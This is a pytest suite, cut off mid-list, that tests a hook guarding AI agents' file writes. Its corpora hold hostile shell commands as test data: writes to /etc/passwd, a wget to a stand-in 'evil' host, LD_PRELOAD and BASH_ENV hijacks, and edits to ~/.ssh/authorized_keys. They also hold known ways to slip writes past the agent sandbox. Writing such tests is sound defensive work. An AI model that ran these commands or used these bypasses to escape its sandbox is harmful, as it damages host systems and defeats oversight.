"""Tests for the directory-guard bash write-target analyzer (TRDD-899317b3).

`scripts/directory-guard.cjs` is a FAIL-CLOSED PreToolUse hook: it reads a
JSON event on stdin and writes a permission decision on stdout. The bash
analyzer (`detectBashWriteTargets`) is not exported, so — exactly as the hook
runs in production — these tests drive it end-to-end as a real Node subprocess
(no mocks, per this project's no-mock rule), feeding a Bash event and asserting
the returned `hookSpecificOutput.permissionDecision`.

This file is failing-first by design: the parametrized bypass corpus encodes
the 11 verified write-bypasses (quoted/backtick targets, `>|` clobber,
awk/ruby/perl/tar/git-config/env-exec/wget-concat/xargs writes) that the guard
must DENY, plus three payloads that already deny but must report the REAL
destination (not an accidentally-captured token). The benign corpus pins that
the hardening did not start over-blocking legitimate agent commands
(fail-closed must not mean fail-noisy).
"""

from __future__ import annotations

import json
import os
import resource
import shutil
import subprocess
import tempfile
import time
from collections.abc import Iterator
from pathlib import Path

import pytest

PLUGIN_ROOT = Path(__file__).resolve().parents[1]
GUARD = PLUGIN_ROOT / "scripts" / "directory-guard.cjs"

# A sandbox root that exists nowhere real — every forbidden-path assertion is
# relative to it, and benign $WORK writes target paths *inside* it. It must not sit
# under the system temp dir: the guard always allows that, so the $WORK cases would
# pass even if AGENT_WORK_DIR were ignored.
WORK = "/nonexistent/sandbox_dg_test_root"

pytestmark = pytest.mark.skipif(
    shutil.which("node") is None,
    reason="node is required to exercise the directory-guard hook (no mock substitute)",
)


def guard_decision(command: str, work_dir: str = WORK, cwd: Path | None = None) -> tuple[str, str]:
    """Run the guard hook for a Bash command; return (decision, reason).

    Mirrors the real hook contract: a PreToolUse event on stdin, AGENT_WORK_DIR
    in the environment, a JSON decision envelope on stdout. ``cwd`` is the folder
    the agent is in, which decides what a relative path means.
    """
    return tool_decision("Bash", {"command": command}, work_dir, cwd)


def tool_decision(tool: str, tool_input: dict, work_dir: str, cwd: Path | None) -> tuple[str, str]:
    """Run the guard hook for any tool call; return (decision, reason)."""
    event = {"tool_name": tool, "tool_input": tool_input}
    env = os.environ.copy()
    env["AGENT_WORK_DIR"] = work_dir
    proc = subprocess.run(
        ["node", str(GUARD)],
        input=json.dumps(event),
        capture_output=True,
        text=True,
        env=env,
        timeout=30,
        cwd=cwd,
        check=False,
    )
    assert proc.returncode == 0, f"guard exited {proc.returncode}: {proc.stderr}"
    # Every caller of this helper sets AGENT_WORK_DIR, so the guard always reaches a
    # real decision and never abstains. Say so explicitly: an empty stdout here would
    # otherwise surface as a bare JSONDecodeError that hides which branch changed.
    assert proc.stdout.strip(), (
        "guard abstained (empty stdout) with AGENT_WORK_DIR set — it should have "
        "reached an allow/deny decision. A sandboxed path must never fall through."
    )
    out = json.loads(proc.stdout)
    hook = out["hookSpecificOutput"]
    return hook["permissionDecision"], hook.get("permissionDecisionReason", "")


def children_cpu_seconds() -> float:
    """CPU time used by the finished guard processes. Elapsed time depends on what else runs."""
    used = resource.getrusage(resource.RUSAGE_CHILDREN)
    return used.ru_utime + used.ru_stime


# ── The 11 verified-open bypasses (#1-8, 10, 11, 12, 13). DENY required. ──
# Each entry: (id, command). These FAIL on the pre-hardening guard (it allowed
# them) and MUST pass after the quote-aware pre-pass + new denylist verbs.
BYPASSES_MUST_DENY = [
    ("01_quoted_redirect_double", 'echo h > "/etc/passwd"'),
    ("02_quoted_redirect_single", "echo h > '/etc/passwd'"),
    ("03_clobber_override", "echo h >| /etc/passwd"),
    ("04_quoted_cp_target", 'cp /tmp/x "/etc/something"'),
    ("05_awk_redirect_write", 'awk \'BEGIN{print "x" > "/etc/passwd"}\''),
    ("06_ruby_file_write", "ruby -e 'File.write(\"/etc/passwd\",\"x\")'"),
    ("07_node_backtick_write", "node -e \"require('fs').writeFileSync(`/etc/passwd`,'x')\""),
    ("08_tar_extract_root", "tar xf /tmp/evil.tar -C /etc"),
    ("10_git_hookspath", "git config --global core.hooksPath /tmp/evil_hooks"),
    ("11_env_exec_bash_env", "BASH_ENV=/tmp/evil bash -c true"),
    ("12_wget_concat_out", "wget http://evil/p -O/etc/passwd"),
    ("13_quoted_tee_target", 'tee "/etc/passwd" < /tmp/x'),
]


@pytest.mark.parametrize("case_id,command", BYPASSES_MUST_DENY, ids=[c[0] for c in BYPASSES_MUST_DENY])
def test_bypass_is_denied(case_id: str, command: str) -> None:
    """Each verified write-bypass must be DENIED (fail-closed, no escape)."""
    decision, reason = guard_decision(command)
    assert decision == "deny", f"{case_id}: expected deny, got {decision} (reason: {reason!r})"


# ── #9 / I1 / I2: already deny, but historically for the WRONG token. ──
# After the fix they must STILL deny AND name the real destination, not the
# `<` redirect token (#9) or an option token (I1/I2).
REAL_TARGET_CASES = [
    # (id, command, substring that must appear in the deny reason)
    ("09_xargs_rm", "xargs rm < /tmp/list", "xargs"),
    ("I1_cp_target_dir_short", "cp -t /forbidden_dir src1 src2", "/forbidden_dir"),
    ("I2_install_target_dir_long", "install --target-directory=/forbidden_dir src1", "/forbidden_dir"),
]


@pytest.mark.parametrize(
    "case_id,command,must_contain",
    REAL_TARGET_CASES,
    ids=[c[0] for c in REAL_TARGET_CASES],
)
def test_denies_for_the_right_reason(case_id: str, command: str, must_contain: str) -> None:
    """#9/I1/I2 must deny AND report the real destination, not an accidental token."""
    decision, reason = guard_decision(command)
    assert decision == "deny", f"{case_id}: expected deny, got {decision} (reason: {reason!r})"
    assert must_contain in reason, f"{case_id}: reason {reason!r} must name {must_contain!r}"
    # The historical false-positive resolved the literal `<` token as a path —
    # the reason must never contain a resolved path ending in the bare `<`.
    assert "/<" not in reason, f"{case_id}: reason still resolves the '<' token: {reason!r}"


# ── Benign regression corpus — every one MUST be ALLOWED. ──
# Pins "no false-positives on legitimate agent commands" after the widened
# match surface. $WORK-relative paths and /tmp are the agent's write roots.
BENIGN_MUST_ALLOW = [
    ("echo_into_work", f"echo x > {WORK}/f"),
    ("cp_within_work", f"cp {WORK}/a {WORK}/b"),
    ("tee_within_work", f"tee {WORK}/log"),
    ("python_print_no_write", 'python -c "print(1)"'),
    ("git_status", "git status"),
    ("git_config_global_username", "git config --global user.name x"),
    ("git_config_global_get", "git config --global --get user.name"),
    ("tar_list_only", "tar tf x.tar"),
    ("redirect_into_tmp", "echo h > /tmp/ok.txt"),
    ("clobber_into_tmp", "echo h >| /tmp/ok.txt"),
    ("wget_concat_into_tmp", "wget http://x/p -O/tmp/ok.bin"),
    ("xargs_echo_safe", "echo a | xargs echo"),
    ("cp_within_tmp", "cp /tmp/a /tmp/b"),
    ("tar_extract_into_tmp", "tar xf /tmp/a.tar -C /tmp"),
    ("tar_create_archive", "tar czf /tmp/out.tar /tmp/dir"),
    ("perl_no_write", "perl -e 'print 1'"),
    ("ruby_no_write", 'ruby -e "puts 42"'),
    ("curl_no_output_flag", "curl http://example.com"),
    ("awk_no_redirect", "awk '{print $1}' /tmp/f"),
    # `ENV=` appears but NOT as a leading exec-env prefix → must still allow.
    ("env_substring_in_make", "make BUILD_ENV=prod"),
    ("env_substring_in_echo", "echo ENV=/x"),
    # A benign leading var assignment (not one of the exec-hijack names).
    ("benign_var_prefix", "FOO=bar echo hi"),
    ("path_prefix_assignment", "PATH=/tmp/bin:$PATH ls"),
]


@pytest.mark.parametrize("case_id,command", BENIGN_MUST_ALLOW, ids=[c[0] for c in BENIGN_MUST_ALLOW])
def test_benign_is_allowed(case_id: str, command: str) -> None:
    """Legitimate in-sandbox / temp commands must be ALLOWED (no over-blocking)."""
    decision, reason = guard_decision(command)
    assert decision == "allow", f"{case_id}: expected allow, got {decision} (reason: {reason!r})"


# ── Sanity baseline — the pre-existing correct behavior must be preserved. ──
SANITY_DENY = [
    ("plain_redirect_passwd", "echo h > /etc/passwd"),
    ("rm_rf_etc", "rm -rf /etc/important"),
    # Backtick targets (command-substitution syntax) are stripped by the
    # quote-aware pre-pass like any other quote, exposing the inner path.
    ("backtick_cp_target", "cp /tmp/x `/etc/passwd`"),
    ("backtick_tee_target", "tee `/etc/passwd`"),
    # perl -e inline write, every exec-env hijack var, concatenated curl -o,
    # xargs <writer>, and an exec-env var AFTER a separator.
    ("perl_inline_write", 'perl -e \'open(F,">","/etc/passwd")\''),
    ("env_ld_preload", "LD_PRELOAD=/tmp/evil.so ls"),
    ("env_env_var", "ENV=/tmp/x sh -c true"),
    ("env_shellopts", "SHELLOPTS=xtrace bash script.sh"),
    ("curl_concat_output", "curl http://x -o/etc/passwd"),
    ("xargs_cp_target_dir", "xargs cp -t /etc < list"),
    ("env_exec_after_separator", "true; BASH_ENV=/tmp/e bash -c x"),
]


@pytest.mark.parametrize("case_id,command", SANITY_DENY, ids=[c[0] for c in SANITY_DENY])
def test_sanity_baseline_deny(case_id: str, command: str) -> None:
    """The original (already-correct) deny cases still deny after hardening."""
    decision, _ = guard_decision(command)
    assert decision == "deny", f"{case_id}: expected deny, got {decision}"


def test_non_agent_session_without_work_dir_abstains_instead_of_allowing() -> None:
    """No AGENT_WORK_DIR and no agent marker → an ordinary session the guard must not
    sandbox (#22: denying it bricked every interactive session machine-wide) — but it
    must ABSTAIN, not "allow".

    This assertion was `== "allow"` until 2026-08-05, and that was a permission bypass.
    `permissionDecision: "allow"` is not "step aside" — it is an affirmative override
    that skips the user's permission prompt AND their configured rules. Because this
    hook matches Bash|Write|Edit|NotebookEdit, returning it on the non-agent path meant
    that installing this plugin silently auto-approved the four highest-risk tools in
    every ordinary session. Measured before the fix, in a plain session: a Write to
    /etc/hosts came back "allow".

    Emitting nothing satisfies #22 exactly as well — abstaining is not denying, so no
    session is bricked — while leaving the user's own settings in charge. The bar is
    therefore EMPTY STDOUT; `allow` is asserted against explicitly so a future
    over-correction back to it fails here loudly rather than passing as "not denied".
    """
    event = {"tool_name": "Bash", "tool_input": {"command": f"echo x > {WORK}/f"}}
    env = os.environ.copy()
    env.pop("AGENT_WORK_DIR", None)
    # Ensure a truly marker-less (non-agent) context — BOTH positive markers
    # must be absent, or a host env leak would flip this test to deny.
    env.pop("AID_AUTH", None)
    env.pop("AIMAESTRO_AGENT", None)
    proc = subprocess.run(
        ["node", str(GUARD)],
        input=json.dumps(event),
        capture_output=True,
        text=True,
        env=env,
        timeout=30,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    assert proc.stdout.strip() == "", (
        f"the guard must ABSTAIN (emit nothing) on a non-agent session, but it emitted "
        f"{proc.stdout.strip()!r}. If this is 'allow', the permission bypass is back: it "
        f"auto-approves Bash/Write/Edit/NotebookEdit in every ordinary session. The fix "
        f"for a bricked session is to abstain, never to allow."
    )


@pytest.mark.parametrize(
    "marker_env",
    [{"AID_AUTH": "test-agent-bearer-token"}, {"AIMAESTRO_AGENT": "1"}],
    ids=["aid_auth", "aimaestro_agent"],
)
def test_agent_context_without_work_dir_fails_closed(marker_env: dict) -> None:
    """An AI-Maestro AGENT (either positive marker: AID_AUTH or AIMAESTRO_AGENT)
    whose AGENT_WORK_DIR failed to get set → FAIL-CLOSED (deny): a real agent
    must never write with an undetermined sandbox root (#22, marker set per PR #28)."""
    event = {"tool_name": "Bash", "tool_input": {"command": f"echo x > {WORK}/f"}}
    env = os.environ.copy()
    env.pop("AGENT_WORK_DIR", None)
    env.pop("AID_AUTH", None)
    env.pop("AIMAESTRO_AGENT", None)
    env.update(marker_env)
    proc = subprocess.run(
        ["node", str(GUARD)],
        input=json.dumps(event),
        capture_output=True,
        text=True,
        env=env,
        timeout=30,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    hook = json.loads(proc.stdout)["hookSpecificOutput"]
    assert hook["permissionDecision"] == "deny"


def _guard_min_ms(payload: str, runs: int = 3) -> float:
    """Fastest of `runs` guard invocations, in ms.

    MIN, not mean: every sample carries the same fixed cost (Node cold-start)
    plus scheduling noise that can only ADD. The minimum is therefore the least
    contaminated estimate of the real cost, which is what a scaling comparison
    needs.
    """
    best = float("inf")
    for _ in range(runs):
        t0 = time.perf_counter()
        decision, _ = guard_decision(payload)
        best = min(best, (time.perf_counter() - t0) * 1000.0)
        assert decision == "deny", "a long quoted arg must not hide the redirect target"
    return best


def test_payload_length_does_not_change_the_cost_no_redos() -> None:
    """Catastrophic backtracking is a SCALING property — so assert scaling, not a stopwatch.

    This replaces an absolute `elapsed_ms < 2000` ceiling that was measuring the
    wrong quantity. `detectBashWriteTargets` is not exported, so each call spawns
    Node, and the wall time is dominated by process cold-start rather than by the
    regexes under test. Measured 2026-08-11 on a loaded box (load avg 176): bare
    `node -e ''` took 890-1220ms by itself, and the old assertion failed at 3024ms
    with no regression whatsoever — it was a machine-load test wearing a ReDoS
    test's costume, red on a busy machine and green on an idle one.

    The honest form of "no catastrophic backtracking" is that cost must not grow
    with input length. Measured across an 1100x length range on the same box:

        14 chars -> 752ms   |   2000 chars -> 690ms   |   16000 chars -> 854ms

    Flat, and the ordering is noise. Real backtracking would blow the RATIO up by
    orders of magnitude at 16000 chars, and a ratio is immune to load because both
    measurements pay the same cold-start on the same machine at the same moment.

    The absolute bound that remains is a HANG detector, deliberately far above any
    plausible cold-start, so it can only fire on something genuinely pathological.
    """
    short_ms = _guard_min_ms("echo a > /etc/passwd")
    huge_ms = _guard_min_ms('echo "' + "a" * 16_000 + '" > /etc/passwd')

    # An 1100x longer payload may cost a little more; it must not cost a MULTIPLE.
    assert huge_ms < short_ms * 3.0 + 1000.0, (
        f"16000-char payload took {huge_ms:.0f}ms vs {short_ms:.0f}ms for a short one — "
        "cost is scaling with input length (ReDoS / catastrophic backtracking?)"
    )
    # Hang detector only. Not a performance budget: on a loaded box the floor is
    # Node's cold-start, which is not what this test is about.
    assert huge_ms < 30_000.0, f"guard took {huge_ms:.0f}ms — hung?"


# ── ai-maestro#123 acceptance corpus (TRDD-4Y2LKKSZ) — the quote-aware redirect
# scanner + /dev/* sink allowance. Each entry is an acceptance checkbox from the
# MANAGER durable work order (comment 5198192106), driven as a REAL command
# through the guard, exactly as the order requires ("assert on exit status and
# whether the command actually ran — never on message text alone"; here the
# guard IS the unit, so the assertion is its decision). The true-positive rows
# run IN THE SAME parametrized suite, so a "fix" that simply disabled the guard
# cannot pass this file.
WO123_MUST_ALLOW = [
    # (a) /dev sinks — the documented discard idiom must work.
    ("wo123_devnull", "echo hi >/dev/null"),
    ("wo123_devnull_dup", "ls /nonexistent >/dev/null 2>&1; echo $?"),
    ("wo123_devstderr", "echo warn >/dev/stderr"),
    ("wo123_tee_devnull", "produce | tee /dev/null"),
    # (b) quoted `>` is data, not a redirect — the order's own repro first.
    ("wo123_placeholder_prose", 'echo "quoted data with a placeholder /Users/<owner>/agents/frank"'),
    ("wo123_dquote_prose", 'echo "a quoted redirect > /outside/path in prose"'),
    ("wo123_squote_prose", "echo 'a > /etc/x in prose'"),
    ("wo123_escaped_gt", "echo a \\> /etc/x"),
    ("wo123_arith_shift", "echo $((1<<2))"),
    # heredoc body containing <placeholder>, targeting an ALLOWED path.
    ("wo123_heredoc_placeholder", f"cat > {WORK}/out <<EOF\na <placeholder> line\nEOF"),
]


@pytest.mark.parametrize("case_id,command", WO123_MUST_ALLOW, ids=[c[0] for c in WO123_MUST_ALLOW])
def test_wo123_acceptance_allows(case_id: str, command: str) -> None:
    """ai-maestro#123 acceptance: sinks and quoted/escaped `>` must be ALLOWED."""
    decision, reason = guard_decision(command)
    assert decision == "allow", f"{case_id}: expected allow, got {decision} (reason: {reason!r})"


WO123_MUST_DENY = [
    # True positives in the same run — the order's anti-disable clause.
    ("wo123_tp_plain", "echo x > /etc/evil.txt"),
    ("wo123_tp_quoted_target", 'echo h > "/etc/passwd"'),  # operator unquoted → real
    ("wo123_tp_adjacent", 'echo ">" > /etc/x'),  # quoted `>` beside a real one
    ("wo123_tp_append", "echo x >> /etc/evil.txt"),
    ("wo123_tp_heredoc_target", "cat > /etc/bad <<EOF\nbody\nEOF"),  # heredoc's OWN redirect
    ("wo123_tp_interp_body", "sh -c 'echo x > /etc/f'"),  # 1b legacy layer, gated
    # An unterminated heredoc hides its tail → fail-closed rescan must catch this.
    ("wo123_tp_unterminated_heredoc", "cat <<EOF\nbody\necho x > /etc/f"),
]


@pytest.mark.parametrize("case_id,command", WO123_MUST_DENY, ids=[c[0] for c in WO123_MUST_DENY])
def test_wo123_acceptance_denies(case_id: str, command: str) -> None:
    """ai-maestro#123 acceptance: genuine out-of-sandbox writes still DENY, with token+reason."""
    decision, reason = guard_decision(command)
    assert decision == "deny", f"{case_id}: expected deny, got {decision} (reason: {reason!r})"
    # Scope item 4: the reason names the token AND why it was flagged.
    assert "(" in reason and ")" in reason, f"{case_id}: reason lacks a (label): {reason!r}"


# ── Issue #96: the agent normally runs INSIDE its work folder. A target that is
# wrongly resolved as relative then looks like a file in the sandbox. Every deny
# case must hold from there too, not only from a folder that is denied anyway.
ALL_DENY = BYPASSES_MUST_DENY + SANITY_DENY + WO123_MUST_DENY


@pytest.mark.parametrize("command", [c[1] for c in ALL_DENY], ids=[c[0] for c in ALL_DENY])
def test_deny_cases_hold_inside_the_work_folder(command: str, tmp_path: Path) -> None:
    """The deny corpus gives the same answer from the agent's own folder."""
    decision, _ = guard_decision(command, str(tmp_path), cwd=tmp_path)
    assert decision == "deny"


INSIDE_MUST_DENY = [
    ("tilde_redirect", "echo x > ~/.zshrc"),
    ("home_redirect", "echo x > $HOME/.zshrc"),
    ("home_braces_quoted", 'echo x > "${HOME}/.zshrc"'),
    ("tilde_alone", "rm -rf ~"),
    ("tilde_rm", "rm -rf ~/Documents"),
    ("tilde_cp", "cp a ~/.ssh/authorized_keys"),
    ("tilde_tee", "echo x | tee -a ~/.zshrc"),
    ("tilde_sed", "sed -i s/a/b/ ~/.zshrc"),
    ("tilde_target_dir", "cp -t ~/Documents a b"),
    ("other_user_home", "echo x > ~someone/file"),
    ("py_write", """python3 -c 'open("/etc/passwd","w")'"""),
    ("py_append_double_quotes", """python3 -c "open('/etc/passwd', 'a')" """),
    ("py_mode_keyword", """python3 -c 'open("/etc/passwd", encoding="utf8", mode="w")'"""),
    ("py_read_plus", """python3 -c 'open("/etc/passwd","r+")'"""),
    ("py_unknown_mode", """python3 -c 'm="w"; open("/etc/passwd", m)'"""),
    ("py_second_call", """python3 -c 'open("ok.txt","w"); open("/etc/passwd","w")'"""),
    ("py_flags", """python3 -I -c 'open("/etc/passwd","w")'"""),
    ("py_path_with_space", """python3 -c 'open("/etc/a b","w")'"""),
    ("node_single_quotes", """node -e "require('fs').writeFileSync('/etc/passwd','x')" """),
    ("node_append", """node --eval 'fs.appendFile("/etc/passwd","x",()=>{})'"""),
    ("ruby_open_write", """ruby -e 'File.open("/etc/passwd","w")'"""),
    ("perl_two_arguments", """perl -e 'open(F,">/etc/passwd")'"""),
    ("perl_lexical_append", """perl -e 'open(my $f, ">>", "/etc/passwd")'"""),
    ("awk_second_target", """awk '{print > "ok"} {print >> "/etc/passwd"}' in"""),
    ("rm_second_target", "rm -rf build ~/Documents"),
    ("rm_after_separator", "cd x && rm a b /etc/c"),
    ("tee_second_target", "echo x | tee out.txt ~/.zshrc"),
    ("py_rmtree", """python3 -c 'import shutil; shutil.rmtree("/etc/x")'"""),
    ("py_path_write", """python3 -c 'Path("/etc/x").write_text("y")'"""),
    ("node_rm", """node -e 'fs.rmSync("/etc/x",{recursive:true})'"""),
    ("node_stream", """node -e 'fs.createWriteStream("/etc/x")'"""),
    ("ruby_rm_rf", """ruby -e 'FileUtils.rm_rf("/etc/x")'"""),
    ("awk_after_semicolon", """awk 'BEGIN{print "x" > "ok"; print "x" > "/etc/passwd"}'"""),
    ("awk_with_separator_flag", """awk -F';' '{print; print > "/etc/passwd"}' in"""),
    ("quote_in_a_file_name", """echo x > "./a'/../../../../../../../../victim" """),
    ("sh_c_inner_quotes", """sh -c 'echo x > "/etc/x"'"""),
    ("rm_after_variable", "FOO=1 rm build ~/Documents"),
    ("rm_full_path", "/bin/rm build ~/Documents"),
    ("rm_quoted_targets", 'rm "a b" "/etc/c d"'),
    ("rm_after_then", "if true; then rm build /etc/c; fi"),
    ("rm_next_line", "cd x\nrm a /etc/c"),
    ("gawk", """gawk '{print > "/etc/passwd"}' in"""),
]


@pytest.mark.parametrize("command", [c[1] for c in INSIDE_MUST_DENY], ids=[c[0] for c in INSIDE_MUST_DENY])
def test_writes_that_looked_relative_are_denied(command: str, tmp_path: Path) -> None:
    """Home-folder and inline-code targets resolve to where the write really goes."""
    decision, _ = guard_decision(command, str(tmp_path), cwd=tmp_path)
    assert decision == "deny"


INSIDE_MUST_ALLOW = [
    ("relative_redirect", "echo x > out.txt"),
    ("relative_rm", "rm -rf build"),
    ("tilde_in_a_name", "echo x > notes~"),
    ("home_is_only_read", "cat ~/.zshrc $HOME/.profile"),
    ("py_read", """python3 -c 'print(open("/etc/hosts").read())'"""),
    ("py_read_mode", """python3 -c 'open("/etc/hosts", "rb")'"""),
    ("py_read_encoding", """python3 -c 'open("/etc/hosts", encoding="utf8")'"""),
    ("py_relative_write", """python3 -c 'open("out.txt","w")'"""),
    ("py_write_tmp", """python3 -c 'open("/tmp/out.txt","w")'"""),
    ("node_read", """node -e 'fs.readFileSync("/etc/hosts")'"""),
    ("node_relative_write", """node -e 'fs.writeFileSync("out.txt","x")'"""),
    ("ruby_read", """ruby -e 'File.open("/etc/hosts")'"""),
    ("perl_read", """perl -e 'open(F,"<","/etc/hosts")'"""),
    ("awk_relative_write", """awk '{print > "out.txt"}' in"""),
    ("awk_stderr", """awk '{print > "/dev/stderr"}' in"""),
    ("rm_several_relative", "rm -f a b c"),
    ("rm_then_read_outside", "rm a\ncat /etc/hosts"),
    ("docker_rm_flag", "docker run --rm alpine /bin/ls"),
    ("then_rm_in_prose", 'git commit -m "then rm build /etc/obsolete"'),
    ("separator_in_prose", "git commit -m 'clean up; rm build /etc/obsolete'"),
    ("rm_in_a_comment", "ls # then rm build /etc/obsolete"),
    ("rm_in_a_heredoc", "cat > notes <<EOF\nrm build /etc/obsolete\nEOF"),
    ("rm_reads_outside", "rm a b < /etc/hosts"),
    ("quote_in_a_relative_name", """echo x > "it's.txt" """),
    ("rm_in_prose", 'git commit -m "stop using rm on /etc files"'),
    ("py_path_read", """python3 -c 'Path("/etc/hosts").read_text()'"""),
    ("awk_comparison", "awk '$1 > 5 {print}' in"),
]


@pytest.mark.parametrize("command", [c[1] for c in INSIDE_MUST_ALLOW], ids=[c[0] for c in INSIDE_MUST_ALLOW])
def test_ordinary_work_is_still_allowed(command: str, tmp_path: Path) -> None:
    """Writes in the work folder and reads anywhere are not blocked."""
    decision, reason = guard_decision(command, str(tmp_path), cwd=tmp_path)
    assert decision == "allow", reason


def test_home_path_inside_the_work_folder_is_allowed(monkeypatch: pytest.MonkeyPatch) -> None:
    """An agent whose folder is under the home folder can name it with ~."""
    monkeypatch.setenv("HOME", "/nonexistent/home")
    work = "/nonexistent/home/agents/frank"
    assert guard_decision("echo x > ~/agents/frank/out", work)[0] == "allow"
    assert guard_decision("echo x > ~/agents/other/out", work)[0] == "deny"


def test_work_folder_reached_through_a_link(monkeypatch: pytest.MonkeyPatch) -> None:
    """A linked name of the work folder is inside it; a link that leads out is not."""
    # Under the real home folder, because every temp folder on Linux is always allowed.
    with tempfile.TemporaryDirectory(dir=Path.home(), prefix=".dg-test-") as base:
        home = Path(base) / "home"
        work = Path(base) / "disk" / "project"
        other = Path(base) / "disk" / "other"
        for folder in (home, work, other):
            folder.mkdir(parents=True)
        (home / "Code").symlink_to(work.parent)
        monkeypatch.setenv("HOME", str(home))
        assert guard_decision("echo x > ~/Code/project/new/file", str(work), cwd=work)[0] == "allow"
        assert guard_decision("echo x > ~/Code/other/file", str(work), cwd=work)[0] == "deny"


# ── Issue #98: links inside the work folder, and targets after the first one.


@pytest.fixture(scope="module")
def linked_work() -> Iterator[Path]:
    """A work folder with links that stay inside it and links that lead out of it."""
    # Under the real home folder, because every temp folder on Linux is always allowed.
    with tempfile.TemporaryDirectory(dir=Path.home(), prefix=".dg-test-") as base:
        work, other = Path(base) / "work", Path(base) / "other"
        (work / "sub/a/b").mkdir(parents=True)
        (other / "deep").mkdir(parents=True)
        (work / "inner").symlink_to("sub")
        (work / "up").symlink_to("sub/a/b")
        (work / "out").symlink_to(other)
        (work / "relative_out").symlink_to("../other")
        (work / "deep_out").symlink_to(other / "deep")
        (work / "dangling").symlink_to(other / "not-there.txt")
        (work / "chain").symlink_to("out")
        (work / "loop").symlink_to("loop")
        yield work


LINKS_MUST_DENY = [
    ("redirect", "echo a > out/x.txt"),
    ("redirect_new_folder", "echo a > out/new/x.txt"),
    ("relative_link", "echo a > relative_out/x.txt"),
    ("link_to_a_link", "echo a > chain/x.txt"),
    ("missing_file_behind_a_link", "echo a > dangling"),
    ("parent_of_a_link", "echo a > deep_out/../x"),
    ("parent_of_a_link_by_name", "echo a > up/../../x"),
    ("rm_behind_a_link", "rm out/x.txt"),
    ("rm_link_with_slash", "rm -rf out/"),
    ("rm_everything_behind_a_link", "rm -rf out/*"),
    ("cp_into_a_link", "cp a out"),
    ("tee_follows_a_link", "echo a | tee dangling"),
    ("inline_code", """python3 -c 'open("out/x","w")'"""),
]


@pytest.mark.parametrize("command", [c[1] for c in LINKS_MUST_DENY], ids=[c[0] for c in LINKS_MUST_DENY])
def test_link_that_leads_out_is_denied(command: str, linked_work: Path) -> None:
    """A write lands where the link leads, so that place is checked."""
    assert guard_decision(command, str(linked_work), cwd=linked_work)[0] == "deny"


LINKS_MUST_ALLOW = [
    ("link_inside", "echo a > inner/x"),
    ("rm_the_link_itself", "rm out"),
    ("rm_several_links", "rm -f out dangling loop"),
    ("read_through_a_link", "cat out/x.txt > a.txt"),
    ("loop", "echo a > loop/x"),
]


@pytest.mark.parametrize("command", [c[1] for c in LINKS_MUST_ALLOW], ids=[c[0] for c in LINKS_MUST_ALLOW])
def test_harmless_use_of_a_link_is_allowed(command: str, linked_work: Path) -> None:
    """Links that stay inside, and removing a link, are ordinary work."""
    decision, reason = guard_decision(command, str(linked_work), cwd=linked_work)
    assert decision == "allow", reason


@pytest.mark.parametrize(
    "name,expected",
    [
        ("a.txt", "allow"),
        ("new/folder/a.txt", "allow"),
        ("inner/a.txt", "allow"),
        ("out/a.txt", "deny"),
        ("out/new/a.txt", "deny"),
        ("dangling", "deny"),
        ("deep_out/../a.txt", "deny"),
        ("up/../../a.txt", "deny"),
    ],
)
@pytest.mark.parametrize("tool", ["Write", "Edit"])
def test_file_tools_follow_links(tool: str, name: str, expected: str, linked_work: Path) -> None:
    """Write and Edit are judged by where the file lands, also when it is not there yet."""
    call = {"file_path": f"{linked_work}/{name}"}
    assert tool_decision(tool, call, str(linked_work), linked_work)[0] == expected


def test_file_tools_read_a_tilde_as_the_home_folder(linked_work: Path) -> None:
    """`~/x` is not a file in the work folder."""
    assert tool_decision("Write", {"file_path": "~/x"}, str(linked_work), linked_work)[0] == "deny"


def test_own_state_folder_swapped_for_a_link(linked_work: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """An agent cannot open a new place by turning its message folder into a link."""
    agents = linked_work.parent / "home/.agent-messaging/agents"
    agents.mkdir(parents=True)
    monkeypatch.setenv("HOME", str(linked_work.parent / "home"))
    command = "echo a > ~/.agent-messaging/agents/work/x"
    assert guard_decision(command, str(linked_work), cwd=linked_work)[0] == "allow"
    (agents / "work").symlink_to(linked_work.parent / "other")
    assert guard_decision(command, str(linked_work), cwd=linked_work)[0] == "deny"


def test_link_in_the_temp_folder_that_leads_out(linked_work: Path) -> None:
    """The temp folder is allowed, the place behind a link in it is not."""
    with tempfile.TemporaryDirectory(prefix="dg-test-") as temp:
        if guard_decision(f"echo a > {temp}/x", str(linked_work), cwd=linked_work)[0] != "allow":
            pytest.skip("the temp folder of this system is not the one that is always allowed")
        (Path(temp) / "away").symlink_to(linked_work.parent / "other")
        assert guard_decision(f"echo a > {temp}/away/x", str(linked_work), cwd=linked_work)[0] == "deny"


LATER_TARGETS_MUST_DENY = [
    ("sh_c", "sh -c 'rm a.txt /etc/zz'"),
    ("sh_login_flags", "/bin/zsh -lc 'rm a.txt /etc/zz'"),
    ("option_before_script", 'bash -o pipefail -c "echo a | tee a.txt /etc/zz"'),
    ("eval", "eval 'rm a.txt /etc/zz'"),
    ("shell_in_shell", "sh -c \"sh -c 'rm a.txt /etc/zz'\""),
    ("too_deep", "eval eval eval eval eval eval rm a.txt"),
    ("after_heredoc", "cat <<EOF > a.txt\nhi\nEOF\nrm a.txt /etc/zz"),
    ("after_two_heredocs", "cat <<A <<'B'\n1\nA\n2\nB\nrm a.txt /etc/zz"),
    ("after_tabbed_heredoc", "cat <<-EOF\n\thi\n\tEOF\nrm a.txt /etc/zz"),
    ("after_partly_quoted_tag", 'cat <<E"OF"\nhi\nEOF\nrm a.txt /etc/zz'),
    ("after_escaped_tag", "cat <<\\EOF\nhi\nEOF\nrm a.txt /etc/zz"),
    ("after_heredoc_that_never_ends", "cat <<EOF\nhi\nrm a.txt /etc/zz"),
    ("script_after_options_with_values", "bash -co pipefail 'rm a.txt /etc/zz'"),
    ("script_after_end_of_options", "sh -c -- 'rm a.txt /etc/zz'"),
    ("on_the_heredoc_line", "cat <<EOF | tee a.txt /etc/zz\nhi\nEOF"),
    ("after_a_shift", "echo $((1<<2))\nrm a.txt /etc/zz"),
    ("after_fd_copy", "rm a.txt 2>&1 /etc/zz"),
    ("after_both_redirect", "rm a.txt &>/dev/null /etc/zz"),
]


@pytest.mark.parametrize(
    "command", [c[1] for c in LATER_TARGETS_MUST_DENY], ids=[c[0] for c in LATER_TARGETS_MUST_DENY]
)
def test_later_target_is_denied(command: str, tmp_path: Path) -> None:
    """The second target counts as much as the first, wherever the command stands."""
    assert guard_decision(command, str(tmp_path), cwd=tmp_path)[0] == "deny"


LATER_TARGETS_MUST_ALLOW = [
    ("sh_c_inside", "sh -c 'rm a.txt b.txt'"),
